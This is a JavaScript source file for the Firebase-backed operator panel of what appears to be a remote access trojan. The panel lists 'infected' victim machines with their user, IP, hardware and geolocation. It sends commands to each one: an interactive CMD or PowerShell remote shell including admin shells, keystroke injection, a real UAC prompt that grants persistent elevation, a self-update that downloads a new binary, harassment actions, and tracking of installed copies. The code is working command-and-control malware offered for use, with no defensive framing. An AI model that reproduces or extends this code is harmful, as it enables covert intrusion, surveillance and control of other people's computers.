import { firebaseConfig } from './firebase-config.js';
import { initializeApp } from 'https://www.gstatic.com/firebasejs/10.12.0/firebase-app.js';
import {
  getAuth, signInWithEmailAndPassword, signOut, onAuthStateChanged,
} from 'https://www.gstatic.com/firebasejs/10.12.0/firebase-auth.js';
import {
  getFirestore, collection, doc,
  onSnapshot, updateDoc, addDoc, getDocs, deleteDoc, writeBatch,
  getDoc, setDoc,
  serverTimestamp, query, orderBy, limit,
} from 'https://www.gstatic.com/firebasejs/10.12.0/firebase-firestore.js';

// ─── COMMAND SCHEMA ───────────────────────────────────────────────────────────
// Define the UI for each command: icon, description, and form fields.
// To add a new command: add an entry here and a matching handler in receiver/commands/.
const COMMANDS = {
  ALERT: {
    label: 'ALERT', icon: '⚠️', desc: 'Open native popup alert windows with message and optional image',
    fields: [
      { name: 'phrase',    label: 'Message',           type: 'text',   placeholder: 'Alert text' },
      { name: 'imageUrl',  label: 'Image URL',          type: 'text',   placeholder: 'https://... (optional)' },
      { name: 'width',     label: 'Width (px)',         type: 'number', min: 200, max: 800, default: 400 },
      { name: 'height',    label: 'Height (px)',        type: 'number', min: 80,  max: 600, default: 400 },
      { name: 'iteration', label: 'Number of windows', type: 'number', min: 1,   max: 50,  default: 5 },
    ],
  },
  SPEAK: {
    label: 'SPEAK', icon: '🔊', desc: 'Text-to-speech on the victim machine',
    fields: [
      { name: 'phrase', label: 'Phrase to speak', type: 'text', placeholder: 'What will it say?' },
    ],
  },
  BEEP: {
    label: 'BEEP', icon: '🔔', desc: 'System beep at a custom frequency',
    fields: [
      { name: 'frequency', label: 'Frequency (37–32767 Hz)', type: 'number', min: 37,  max: 32767, default: 800 },
      { name: 'duration',  label: 'Duration (ms)',           type: 'number', min: 0,   max: 32767, default: 1000 },
    ],
  },
  SCREEN_OFF: {
    label: 'SCREEN OFF', icon: '🖥️', desc: 'Turn off the monitor without locking the session',
    fields: [],
  },
  CRAZY_MOUSE: {
    label: 'CRAZY MOUSE', icon: '🖱️', desc: 'Move the cursor to random positions',
    fields: [
      { name: 'duration', label: 'Total duration (ms)',        type: 'number', min: 100, default: 5000 },
      { name: 'interval', label: 'Interval between jumps (ms)', type: 'number', min: 10,  default: 50 },
    ],
  },
  OPEN_URL: {
    label: 'OPEN URL', icon: '🌐', desc: 'Open a URL in the default browser',
    fields: [
      { name: 'url',       label: 'URL',             type: 'text',   placeholder: 'https://...' },
      { name: 'iteration', label: 'Times to open',   type: 'number', min: 1, max: 20, default: 1 },
    ],
  },
  CLOSE_ALL: {
    label: 'CLOSE ALL', icon: '❌', desc: 'Force-close all windows',
    fields: [],
  },
  MINIMIZE_ALL: {
    label: 'MINIMIZE ALL', icon: '🗕', desc: 'Minimize all open windows  (Win+D)',
    fields: [],
  },
  EVIL_NOTE: {
    label: 'EVIL NOTE', icon: '📝', desc: 'Open Notepad and type text  ({ENTER} = newline)',
    fields: [
      { name: 'text', label: 'Text to type', type: 'textarea', placeholder: 'Hello world{ENTER}Line two' },
    ],
  },
  PRESS_KEYS: {
    label: 'PRESS KEYS', icon: '⌨️', desc: 'Inject keystrokes (SendKeys syntax)',
    fields: [
      { name: 'keys', label: 'Keys', type: 'text', placeholder: '^c  {ENTER}  %{F4}' },
    ],
  },
  VOLUME_CONTROL: {
    label: 'VOLUME', icon: '🔉', desc: 'System volume control',
    fields: [
      { name: 'action', label: 'Action', type: 'select', options: [
        { value: 'mute',    label: 'Mute' },
        { value: 'unmute',  label: 'Unmute' },
        { value: 'max',     label: 'Max Volume (100%)' },
        { value: 'min',     label: 'Min Volume (0%)' },
        { value: 'percent', label: 'Set custom %' },
      ]},
      { name: 'percent', label: 'Custom volume % (0–100)  — used only when action = "Set custom %"',
        type: 'number', min: 0, max: 100, default: 50 },
    ],
  },
  PLAY_SOUND: {
    label: 'PLAY SOUND', icon: '🎵', desc: 'Play a bundled audio file',
    fields: [
      { name: 'filename', label: 'Sound', type: 'select', options: [
        { value: 'glitch.wav',               label: 'Glitch' },
        { value: 'sexo-anal.wav',            label: 'Sexo Anal' },
        { value: 'corazon-no-seas-codo.wav', label: 'Corazón No Seas Codo' },
        { value: 'brainrot-ringtone.wav',    label: 'Brainrot Ringtone' },
        { value: 'necesito-pito.wav',        label: 'Necesito Pito' },
        { value: 'obedece-a-la-morsa.wav',   label: 'Obedece a la Morsa' },
      ]},
      { name: 'maxVolumeLoop', label: 'Max Volume Loop — unmute + max vol every 400ms', type: 'checkbox', default: false },
    ],
  },
  STOP_SOUND: {
    label: 'STOP SOUND', icon: '⏹', desc: 'Stop audio playback and volume loop',
    fields: [],
  },
  UAC_SPAM: {
    label: 'UAC SPAM', icon: '🛡️', desc: 'Show a UAC elevation dialog on the victim — no real effect, just annoying',
    fields: [],
  },
  UAC_LEGIT: {
    label: 'UAC LEGIT', icon: '🔑', desc: 'Show a real UAC prompt for wininit.exe. If approved, all future startups run elevated with no further prompts',
    fields: [],
  },
  SHELL_START: {
    label: 'SHELL', icon: '⟩_', desc: 'Open an interactive remote shell on the agent',
    fields: [
      { name: 'shell', label: 'Shell type', type: 'select', options: [
        { value: 'cmd',       label: 'CMD  (Windows Command Prompt)' },
        { value: 'ps',        label: 'PowerShell' },
        { value: 'cmd-admin', label: '⚡ CMD  (Admin)', adminOnly: true },
        { value: 'ps-admin',  label: '⚡ PowerShell  (Admin)', adminOnly: true },
      ]},
    ],
  },
  CLEAN: {
    label: 'CLEAN', icon: '🧹', desc: 'Remove all traces of the infection from the device. Irreversible.',
    fields: [], confirm: true,
  },
};
// ─────────────────────────────────────────────────────────────────────────────

// ─── FIREBASE ─────────────────────────────────────────────────────────────────
const app  = initializeApp(firebaseConfig);
const auth = getAuth(app);
const db   = getFirestore(app);

// ─── STATE ────────────────────────────────────────────────────────────────────
let selectedAgentId    = null;
let agentsUnsubscribe  = null;
let historyUnsubscribe = null;
let agentsCache        = {};   // { [agentId]: agentData }

// Shell terminal state
let shellActive        = false;
let shellType          = 'cmd';
let shellIsAdmin       = false;
let shellLastOutputId  = '';
let shellLines         = [];
let waitingDotsEl      = null;

// MORE DETAILS panel state
let detailsExpanded = false;

// ─── DOM HELPERS ──────────────────────────────────────────────────────────────
const $ = id => document.getElementById(id);

function escapeHtml(str) {
  return String(str)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;')
    .replace(/>/g, '&gt;').replace(/"/g, '&quot;');
}

function timeAgo(ms) {
  const s = Math.floor((Date.now() - ms) / 1000);
  if (s < 60)    return `${s}s ago`;
  if (s < 3600)  return `${Math.floor(s / 60)}m ago`;
  if (s < 86400) return `${Math.floor(s / 3600)}h ago`;
  return `${Math.floor(s / 86400)}d ago`;
}

function fmtDate(ts) {
  if (!ts?.toDate) return '—';
  const d = ts.toDate();
  const pad = n => String(n).padStart(2, '0');
  const months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
  return `${pad(d.getDate())} ${months[d.getMonth()]} ${d.getFullYear()}  ${pad(d.getHours())}:${pad(d.getMinutes())}:${pad(d.getSeconds())}`;
}

function truncate(str, n) {
  return str.length > n ? str.slice(0, n) + '…' : str;
}

// Un agente está online si actualizó lastSeen hace menos de 60s y su status es "online"
function isOnline(data) {
  if (!data?.lastSeen?.toMillis) return false;
  return data.status === 'online' && (Date.now() - data.lastSeen.toMillis()) / 1000 < 60;
}

// ─── NAV ──────────────────────────────────────────────────────────────────────
window.switchSection = function(name) {
  ['console', 'settings'].forEach(s => {
    $(`section-${s}`).classList.toggle('hidden', s !== name);
    $(`nav-${s}`).classList.toggle('active', s === name);
  });
  if (name === 'settings') loadSettings();
};

// ─── SETTINGS ─────────────────────────────────────────────────────────────────
async function loadSettings() {
  const statusEl = $('settings-status');
  statusEl.textContent = 'Loading...';
  statusEl.className = 'settings-status';
  try {
    const snap = await getDoc(doc(db, 'config', 'version'));
    const data  = snap.exists() ? snap.data() : {};
    $('cfg-url').value       = data.url       || '';
    $('cfg-changelog').value = data.changelog || '';
    statusEl.textContent = snap.exists() ? '' : '⚠ Document config/version not found in Firestore — save to create it.';
    if (!snap.exists()) statusEl.className = 'settings-status warn';
  } catch (e) {
    statusEl.textContent = `Error loading: ${e.message}`;
    statusEl.className = 'settings-status error';
  }
}

window.saveSettings = async function() {
  const statusEl  = $('settings-status');
  const url       = $('cfg-url').value.trim();
  const changelog = $('cfg-changelog').value.trim();

  if (!url) { statusEl.textContent = 'URL is required.'; statusEl.className = 'settings-status error'; return; }

  statusEl.textContent = 'Saving...';
  statusEl.className = 'settings-status';
  try {
    await setDoc(doc(db, 'config', 'version'), { url, changelog, updatedAt: serverTimestamp() }, { merge: true });
    statusEl.textContent = '✓ Saved successfully.';
    statusEl.className = 'settings-status ok';
  } catch (e) {
    statusEl.textContent = `Error: ${e.message}`;
    statusEl.className = 'settings-status error';
  }
};

// ─── AUTH ─────────────────────────────────────────────────────────────────────
$('login-btn').addEventListener('click', handleLogin);
$('login-password').addEventListener('keydown', e => { if (e.key === 'Enter') handleLogin(); });
$('logout-btn').addEventListener('click', handleLogout);

onAuthStateChanged(auth, user => {
  if (user) {
    showView('main');
    $('user-email').textContent = user.email;
    subscribeToAgents();
  } else {
    showView('login');
    if (agentsUnsubscribe)  { agentsUnsubscribe();  agentsUnsubscribe  = null; }
    if (historyUnsubscribe) { historyUnsubscribe(); historyUnsubscribe = null; }
    agentsCache = {};
    selectedAgentId = null;
  }
});

function showView(name) {
  document.querySelectorAll('.view').forEach(v => v.classList.remove('active'));
  $(`view-${name}`).classList.add('active');
}

async function handleLogin() {
  const email = $('login-email').value.trim();
  const pass  = $('login-password').value;
  $('login-error').textContent = '';
  try {
    await signInWithEmailAndPassword(auth, email, pass);
  } catch {
    $('login-error').textContent = 'Wrong credentials.';
  }
}

async function handleLogout() {
  selectedAgentId = null;
  await signOut(auth);
}

// ─── AGENT LIST ───────────────────────────────────────────────────────────────
function subscribeToAgents() {
  agentsUnsubscribe = onSnapshot(collection(db, 'agents'), snapshot => {
    agentsCache = {};
    snapshot.forEach(d => { agentsCache[d.id] = d.data(); });
    renderAgentList();
    if (selectedAgentId && agentsCache[selectedAgentId]) updateAgentInfo(selectedAgentId);
  });
}

function renderAgentList() {
  const list  = $('agent-list');
  const total = Object.keys(agentsCache).length;
  $('agent-count').textContent = total;

  if (total === 0) {
    list.innerHTML = '<div class="no-agents">No agents registered</div>';
    return;
  }

  // Sort: favorites first, then online, then offline.
  const sorted = Object.entries(agentsCache).sort(([, a], [, b]) => {
    const fa = a.favorite ? 1 : 0;
    const fb = b.favorite ? 1 : 0;
    if (fb !== fa) return fb - fa;
    return Number(isOnline(b)) - Number(isOnline(a));
  });

  list.innerHTML = sorted.map(([id, d]) => {
    const online   = isOnline(d);
    const selected = id === selectedAgentId ? 'selected' : '';
    const lastSeen = d.lastSeen ? timeAgo(d.lastSeen.toMillis()) : 'never';
    const pending  = d.pendingCommand
      ? `<div class="pending-badge">⟳ ${escapeHtml(d.pendingCommand.status)}...</div>` : '';
    const isFav    = d.favorite === true;

    return `
      <div class="agent-card ${selected}" onclick="selectAgent('${id}')">
        <div class="agent-card-header">
          <span class="status-dot ${online ? 'online' : 'offline'}"></span>
          <span class="agent-hostname">${escapeHtml(d.hostname || id)}</span>
          <span class="version-chip">v${escapeHtml(d.version || '?')}</span>
          <div class="agent-card-actions">
            <button class="card-action-btn ${isFav ? 'fav-active' : ''}"
                    title="${isFav ? 'Quitar favorito' : 'Marcar favorito'}"
                    onclick="event.stopPropagation();toggleFavorite('${id}')">★</button>
            <button class="card-action-btn card-del-btn"
                    title="Eliminar agente"
                    onclick="event.stopPropagation();deleteAgent('${id}')">✕</button>
          </div>
        </div>
        <div class="agent-card-sub">
          <span>${escapeHtml(d.username || '')}</span>
          <span>${escapeHtml(d.localIp || '')}</span>
        </div>
        <div class="agent-card-os">${escapeHtml(d.osVersion || '')}</div>
        <div class="agent-last-seen">Seen: ${lastSeen}</div>
        ${pending}
      </div>`;
  }).join('');
}

// ─── AGENT SELECTION ─────────────────────────────────────────────────────────
window.selectAgent = function(id) {
  if (selectedAgentId !== id) {
    // Reset shell terminal when switching agents.
    shellActive       = false;
    shellIsAdmin      = false;
    shellLastOutputId = '';
    shellLines        = [];
    hideWaitingDots();
    $('shell-panel').classList.add('hidden');
    $('shell-output').innerHTML = '';
    detailsExpanded = false;
  }
  selectedAgentId = id;
  renderAgentList();
  $('no-selection').classList.add('hidden');
  $('agent-panel').classList.remove('hidden');
  updateAgentInfo(id);
  renderCommandGrid();
  subscribeToHistory(id);
};

function updateAgentInfo(id) {
  const d = agentsCache[id];
  if (!d) return;
  const online   = isOnline(d);
  const lastSeen = d.lastSeen ? timeAgo(d.lastSeen.toMillis()) : 'never';

  // Banner de comando pendiente (si hay alguno)
  const pendingHtml = d.pendingCommand ? `
    <div class="pending-banner">
      <span>⟳ <strong>${escapeHtml(d.pendingCommand.type)}</strong> — ${escapeHtml(d.pendingCommand.status)}</span>
      <button class="btn-sm btn-danger" onclick="cancelPending()">⊘ CANCEL</button>
    </div>` : '';

  $('agent-info').innerHTML = `
    ${pendingHtml}
    <div class="info-grid">
      <span class="info-label">HOST</span>     <span>${escapeHtml(d.hostname || '—')}</span>
      <span class="info-label">USER</span>     <span>${escapeHtml(d.username || '—')}</span>
      <span class="info-label">OS</span>       <span>${escapeHtml(d.osVersion || '—')}</span>
      <span class="info-label">ARCH</span>     <span>${escapeHtml(d.arch || '—')}</span>
      <span class="info-label">IP</span>       <span>${escapeHtml(d.localIp || '—')}</span>
      <span class="info-label">VERSION</span>  <span>v${escapeHtml(d.version || '?')}
        <button class="btn-sm btn-update" onclick="updateReceiver()">⬆ UPDATE RECEIVER</button>
      </span>
      <span class="info-label">STATUS</span>
        <span class="status-text ${online ? 'online' : 'offline'}">${online ? '● ONLINE' : '○ OFFLINE'}</span>
      <span class="info-label">LAST SEEN</span>     <span>${lastSeen}</span>
      <span class="info-label">LAST LAUNCH</span>  <span>${fmtDate(d.lastLaunched)}</span>
      <span class="info-label">INFECTED</span>     <span>${fmtDate(d.registeredAt)}</span>
    </div>
    <div class="details-toggle-row">
      <button class="details-toggle-btn" onclick="toggleDetails()">
        ${detailsExpanded ? '▲ LESS DETAILS' : '▼ MORE DETAILS'}
      </button>
      ${detailsExpanded ? `<button class="details-refresh-btn" title="Refresh details" onclick="refreshDetails()">↺</button>` : ''}
    </div>
    ${detailsExpanded ? renderDetailsPanel(d) : ''}`;

  // ── Shell panel ──────────────────────────────────────────────────────────
  const shell = d.shell;
  const nowActive = shell?.active === true;

  if (nowActive && !shellActive) {
    // Session just opened — reset terminal.
    shellActive       = true;
    shellIsAdmin      = shell.elevated === true;
    shellType         = shell.type || 'cmd';
    shellLastOutputId = shell.outputId || '';
    shellLines        = [];
    $('shell-output').innerHTML = '';
    updateShellBadge();
    updateShellPrompt(shell.cwd || '');
    $('shell-panel').classList.remove('hidden');
    $('shell-input').focus();
  } else if (!nowActive && shellActive) {
    // Session closed from receiver side.
    shellActive = false;
    hideWaitingDots();
    $('shell-panel').classList.add('hidden');
  }

  // Auto-update shell elevated state while active (reflects the shell session, not the agent).
  if (shellActive) {
    const newIsAdmin = shell?.elevated === true;
    if (newIsAdmin !== shellIsAdmin) {
      shellIsAdmin = newIsAdmin;
      updateShellBadge();
      updateShellPrompt(shell?.cwd || '');
    }
  }

  if (nowActive && shell?.outputId && shell.outputId !== shellLastOutputId) {
    shellLastOutputId = shell.outputId;
    hideWaitingDots();
    if (shell.output) appendShellLine('output', shell.output);
    updateShellPrompt(shell.cwd || '');
  }
}

// ─── MORE DETAILS ────────────────────────────────────────────────────────────

window.toggleDetails = async function() {
  detailsExpanded = !detailsExpanded;
  if (detailsExpanded && selectedAgentId) {
    const d = agentsCache[selectedAgentId];
    if (!d?.details) {
      // Ask the receiver to collect hardware/copy info and push it to Firestore.
      await updateDoc(doc(db, 'agents', selectedAgentId), {
        pendingCommand: {
          id: Date.now().toString(36), type: 'GET_DETAILS', params: {},
          sentAt: serverTimestamp(), status: 'pending',
        },
      });
    }
  }
  if (selectedAgentId) updateAgentInfo(selectedAgentId);
};

function renderDetailsPanel(d) {
  const det = d.details;

  if (!det) {
    return `<div class="dp-panel"><div class="dp-loading">⟳ Collecting system info…</div></div>`;
  }

  const isAdmin = d.isAdmin === true;

  // GPU — PS may return a string or array for single/multiple GPUs.
  const gpuArr = det.gpus
    ? (Array.isArray(det.gpus) ? det.gpus : [det.gpus]).filter(Boolean)
    : [];
  const gpuHtml = gpuArr.length ? gpuArr.map(escapeHtml).join('<br>') : '—';

  // Physical disks
  const diskArr = det.disks
    ? (Array.isArray(det.disks) ? det.disks : [det.disks]).filter(Boolean)
    : [];
  const disksHtml = diskArr.length ? diskArr.map(escapeHtml).join('<br>') : '—';

  // Logical drives (free/used)
  const driveArr = det.drives
    ? (Array.isArray(det.drives) ? det.drives : [det.drives]).filter(Boolean)
    : [];
  const drivesHtml = driveArr.length ? driveArr.map(escapeHtml).join('<br>') : '';

  // Installed copies list
  const copies = (det.copies || []);
  const copiesHtml = copies.length
    ? copies.map(c => `
        <div class="dp-copy ${c.exists ? 'dp-copy-ok' : 'dp-copy-missing'}">
          <span class="dp-copy-icon">${c.exists ? '✓' : '✗'}</span>
          <span class="dp-copy-path">${escapeHtml(c.path)}</span>
        </div>`).join('')
    : '<span class="dp-na">—</span>';

  return `
    <div class="dp-panel">
      <div class="dp-section">
        <div class="dp-head">PRIVILEGES</div>
        <span class="dp-priv ${isAdmin ? 'dp-admin' : 'dp-user'}">
          ${isAdmin ? '⬤ ELEVATED — Administrator' : '◯ Standard User'}
        </span>
      </div>

      <div class="dp-section">
        <div class="dp-head">HARDWARE</div>
        <div class="dp-grid">
          <span class="dp-lbl">CPU</span>  <span>${escapeHtml(String(det.cpu  || '—'))}</span>
          <span class="dp-lbl">RAM</span>  <span>${escapeHtml(String(det.ram  || '—'))}</span>
          <span class="dp-lbl">GPU</span>  <span>${gpuHtml}</span>
          <span class="dp-lbl">MB</span>   <span>${escapeHtml(String(det.mb   || '—'))}</span>
          <span class="dp-lbl">BIOS</span> <span>${escapeHtml(String(det.bios || '—'))}</span>
        </div>
      </div>

      <div class="dp-section">
        <div class="dp-head">STORAGE</div>
        <div class="dp-disks">${disksHtml}</div>
        ${drivesHtml ? `<div class="dp-drives">${drivesHtml}</div>` : ''}
      </div>

      ${det.location ? `
      <div class="dp-section">
        <div class="dp-head">📍 LOCATION</div>
        <div class="dp-grid">
          <span class="dp-lbl">City</span>    <span>${escapeHtml((det.location.city || '') + (det.location.regionName ? ', ' + det.location.regionName : ''))}</span>
          <span class="dp-lbl">Country</span> <span>${escapeHtml(det.location.country || '—')}</span>
          <span class="dp-lbl">ISP</span>     <span>${escapeHtml(det.location.isp || '—')}</span>
          <span class="dp-lbl">Public IP</span><span>${escapeHtml(det.location.query || '—')}</span>
          <span class="dp-lbl">Coords</span>  <span>${det.location.lat != null ? `${det.location.lat}, ${det.location.lon}` : '—'}</span>
        </div>
      </div>` : ''}

      <div class="dp-section">
        <div class="dp-head">INSTALLED COPIES — ${copies.length} locations</div>
        <div class="dp-copies">${copiesHtml}</div>
      </div>
    </div>`;
}

// ─── SIDEBAR TOGGLE ───────────────────────────────────────────────────────────

window.toggleSidebar = function() {
  const sidebar = document.querySelector('.sidebar');
  const overlay = $('sidebar-overlay');
  const open    = sidebar.classList.toggle('open');
  overlay.classList.toggle('open', open);
};

// ─── SHELL TERMINAL ───────────────────────────────────────────────────────────

function updateShellBadge() {
  const label = shellType === 'ps' ? 'PS' : 'CMD';
  $('shell-badge').textContent = shellIsAdmin ? `${label} ⚡` : label;
  $('shell-badge').classList.toggle('shell-badge-admin', shellIsAdmin);
}

function updateShellPrompt(cwd) {
  const prefix = shellType === 'ps' ? 'PS ' : '';
  const mark   = shellIsAdmin ? ' ⚡' : '';
  $('shell-prompt-text').textContent = prefix + (cwd || '') + '>' + mark + ' ';
  $('shell-cwd-display').textContent = cwd || '';
}

function appendShellLine(type, text, cwd) {
  const out = $('shell-output');
  if (type === 'input') {
    const prefix = shellType === 'ps' ? 'PS ' : '';
    const mark   = shellIsAdmin ? ' ⚡' : '';
    const prompt = prefix + (cwd || '') + '>' + mark + ' ';
    const div = document.createElement('div');
    div.className = 'shl-input';
    div.textContent = prompt + text;
    out.appendChild(div);
  } else {
    const pre = document.createElement('pre');
    pre.className = 'shl-output';
    pre.textContent = text;
    out.appendChild(pre);
  }
  out.scrollTop = out.scrollHeight;
}

function showWaitingDots() {
  if (waitingDotsEl) return;
  const out = $('shell-output');
  waitingDotsEl = document.createElement('div');
  waitingDotsEl.className = 'shl-waiting';
  waitingDotsEl.innerHTML = '<span class="shl-dots">…</span>';
  out.appendChild(waitingDotsEl);
  out.scrollTop = out.scrollHeight;
}

function hideWaitingDots() {
  if (waitingDotsEl) { waitingDotsEl.remove(); waitingDotsEl = null; }
}

window.closeShell = async function() {
  if (!selectedAgentId) return;
  await updateDoc(doc(db, 'agents', selectedAgentId), {
    pendingCommand: {
      id: Date.now().toString(36), type: 'SHELL_STOP', params: {},
      sentAt: serverTimestamp(), status: 'pending',
    },
  });
};

async function sendShellExec(input) {
  if (!selectedAgentId || !input.trim()) return;
  const cwd = agentsCache[selectedAgentId]?.shell?.cwd || '';
  appendShellLine('input', input, cwd);
  showWaitingDots();
  await updateDoc(doc(db, 'agents', selectedAgentId), {
    pendingCommand: {
      id: Date.now().toString(36),
      type: 'SHELL_EXEC',
      params: { input, shellType },
      sentAt: serverTimestamp(),
      status: 'pending',
    },
  });
}

// Shell input: send on Enter.
$('shell-input').addEventListener('keydown', e => {
  if (e.key !== 'Enter') return;
  const val = $('shell-input').value;
  $('shell-input').value = '';
  sendShellExec(val);
});

// ─── COMMAND GRID ─────────────────────────────────────────────────────────────
function renderCommandGrid() {
  $('command-grid').innerHTML = Object.entries(COMMANDS).map(([type, cfg]) => `
    <button class="cmd-btn ${type === 'CLEAN' ? 'danger' : ''}"
            onclick="openCommandModal('${type}')">
      <span class="cmd-icon">${cfg.icon}</span>
      <span class="cmd-label">${cfg.label}</span>
    </button>`).join('');
}

// ─── COMMAND MODAL ────────────────────────────────────────────────────────────
$('modal-close').addEventListener('click',  closeModal);
$('modal-cancel').addEventListener('click', closeModal);
$('modal-overlay').addEventListener('click', e => { if (e.target === $('modal-overlay')) closeModal(); });

window.openCommandModal = function(type) {
  const cfg = COMMANDS[type];
  $('modal-title').textContent = `${cfg.icon}  ${cfg.label}`;

  // For SHELL_START: only show admin shell options when the agent is actually admin.
  const agentIsAdmin = agentsCache[selectedAgentId]?.isAdmin === true;

  const fields = $('modal-fields');
  if (cfg.fields.length === 0) {
    fields.innerHTML = `<p class="confirm-text">${cfg.desc}${cfg.confirm ? ' — Confirm?' : ''}</p>`;
  } else {
    fields.innerHTML = cfg.fields.map(f => {
      if (f.type === 'select') {
        const visibleOpts = (type === 'SHELL_START')
          ? f.options.filter(o => !o.adminOnly || agentIsAdmin)
          : f.options;
        const opts = visibleOpts.map(o =>
          `<option value="${escapeHtml(o.value)}">${escapeHtml(o.label)}</option>`
        ).join('');
        return `<label>${f.label}</label><select id="field-${f.name}">${opts}</select>`;
      }
      if (f.type === 'textarea') {
        return `<label>${f.label}</label>
          <textarea id="field-${f.name}" placeholder="${escapeHtml(f.placeholder || '')}" rows="4"></textarea>`;
      }
      if (f.type === 'checkbox') {
        return `<label class="field-check">
          <input id="field-${f.name}" type="checkbox" ${f.default ? 'checked' : ''}>
          <span>${escapeHtml(f.label)}</span>
        </label>`;
      }
      return `<label>${f.label}</label>
        <input id="field-${f.name}" type="${f.type}"
               placeholder="${escapeHtml(f.placeholder || '')}"
               ${f.min !== undefined ? `min="${f.min}"` : ''}
               ${f.max !== undefined ? `max="${f.max}"` : ''}
               value="${f.default !== undefined ? f.default : ''}">`;
    }).join('');
  }

  $('modal-send').onclick = () => sendCommand(type);
  $('modal-overlay').classList.remove('hidden');
  const first = fields.querySelector('input, select, textarea');
  if (first) setTimeout(() => first.focus(), 50);
};

function closeModal() {
  $('modal-overlay').classList.add('hidden');
}

async function sendCommand(type) {
  if (!selectedAgentId) return;
  const cfg    = COMMANDS[type];
  const params = {};
  cfg.fields.forEach(f => {
    const el = document.getElementById(`field-${f.name}`);
    if (!el) return;
    params[f.name] = f.type === 'checkbox' ? el.checked
                   : f.type === 'number'   ? (parseFloat(el.value) || 0)
                   : el.value;
  });

  await updateDoc(doc(db, 'agents', selectedAgentId), {
    pendingCommand: {
      id: Date.now().toString(36), type, params,
      sentAt: serverTimestamp(), status: 'pending',
    },
  });
  closeModal();
}

window.refreshDetails = async function() {
  if (!selectedAgentId) return;
  const d = agentsCache[selectedAgentId];
  if (d) { delete d.details; updateAgentInfo(selectedAgentId); }
  await updateDoc(doc(db, 'agents', selectedAgentId), {
    pendingCommand: {
      id: Date.now().toString(36), type: 'GET_DETAILS', params: {},
      sentAt: serverTimestamp(), status: 'pending',
    },
  });
};

// ─── MANAGEMENT ACTIONS ───────────────────────────────────────────────────────

window.toggleFavorite = async function(id) {
  const d = agentsCache[id];
  if (!d) return;
  await updateDoc(doc(db, 'agents', id), { favorite: !d.favorite });
};

window.deleteAgent = async function(id) {
  const hostname = agentsCache[id]?.hostname || id;
  if (!confirm(`Delete "${hostname}" from the dashboard?\n\nThis removes the Firestore record. If the receiver is still running on the target it will re-register on its next heartbeat.`)) return;

  // Delete history subcollection first (Firestore doesn't cascade-delete)
  const histSnap = await getDocs(query(collection(db, 'agents', id, 'history'), limit(500)));
  if (!histSnap.empty) {
    const batch = writeBatch(db);
    histSnap.docs.forEach(d => batch.delete(d.ref));
    await batch.commit();
  }
  await deleteDoc(doc(db, 'agents', id));

  if (selectedAgentId === id) {
    selectedAgentId = null;
    detailsExpanded = false;
    $('agent-panel').classList.add('hidden');
    $('no-selection').classList.remove('hidden');
    if (historyUnsubscribe) { historyUnsubscribe(); historyUnsubscribe = null; }
  }
};

// Cancela el comando pendiente limpiando el campo en Firestore
window.cancelPending = async function() {
  if (!selectedAgentId) return;
  await updateDoc(doc(db, 'agents', selectedAgentId), { pendingCommand: null });
};

// Envía el comando UPDATE al receptor seleccionado (descarga y reemplaza el binario)
window.updateReceiver = async function() {
  if (!selectedAgentId) return;
  if (!confirm('Send UPDATE command to this agent?\nThe receiver will download the new binary and restart.')) return;
  await updateDoc(doc(db, 'agents', selectedAgentId), {
    pendingCommand: {
      id: Date.now().toString(36), type: 'UPDATE', params: {},
      sentAt: serverTimestamp(), status: 'pending',
    },
  });
};

// Elimina TODOS los registros del historial del agente seleccionado
window.clearHistory = async function() {
  if (!selectedAgentId) return;
  if (!confirm('Delete all history for this agent?')) return;
  const snap = await getDocs(
    query(collection(db, 'agents', selectedAgentId, 'history'), limit(500))
  );
  if (snap.empty) return;
  const batch = writeBatch(db);
  snap.docs.forEach(d => batch.delete(d.ref));
  await batch.commit();
};

// Elimina un registro individual del historial
window.deleteHistoryItem = async function(agentId, docId) {
  await deleteDoc(doc(db, 'agents', agentId, 'history', docId));
};

// ─── HISTORY ─────────────────────────────────────────────────────────────────
function subscribeToHistory(agentId) {
  if (historyUnsubscribe) historyUnsubscribe();

  const q = query(
    collection(db, 'agents', agentId, 'history'),
    orderBy('executedAt', 'desc'),
    limit(30),
  );

  historyUnsubscribe = onSnapshot(q, snapshot => {
    $('history-count').textContent = snapshot.size;

    if (snapshot.empty) {
      $('history-table').innerHTML = '<div class="no-history">No history yet</div>';
      return;
    }

    $('history-table').innerHTML = `
      <div class="history-header">
        <span>COMMAND</span><span>PARAMS</span><span>TIME</span><span>STATUS</span><span></span>
      </div>
      ${snapshot.docs.map(d => {
        const h         = d.data();
        const paramsStr = Object.values(h.params || {}).join(', ') || '—';
        const execTime  = h.executedAt ? timeAgo(h.executedAt.toMillis()) : '—';
        const ok        = h.result === 'ok';
        return `
          <div class="history-row">
            <span class="h-type">${escapeHtml(h.type)}</span>
            <span class="h-params" title="${escapeHtml(paramsStr)}">${escapeHtml(truncate(paramsStr, 35))}</span>
            <span class="h-time">${execTime}</span>
            <span class="h-result ${ok ? 'ok' : 'err'}">${ok ? '✓ ok' : '✗ err'}</span>
            <span>
              <button class="h-delete" onclick="deleteHistoryItem('${agentId}', '${d.id}')" title="Delete">×</button>
            </span>
          </div>`;
      }).join('')}`;
  });
}
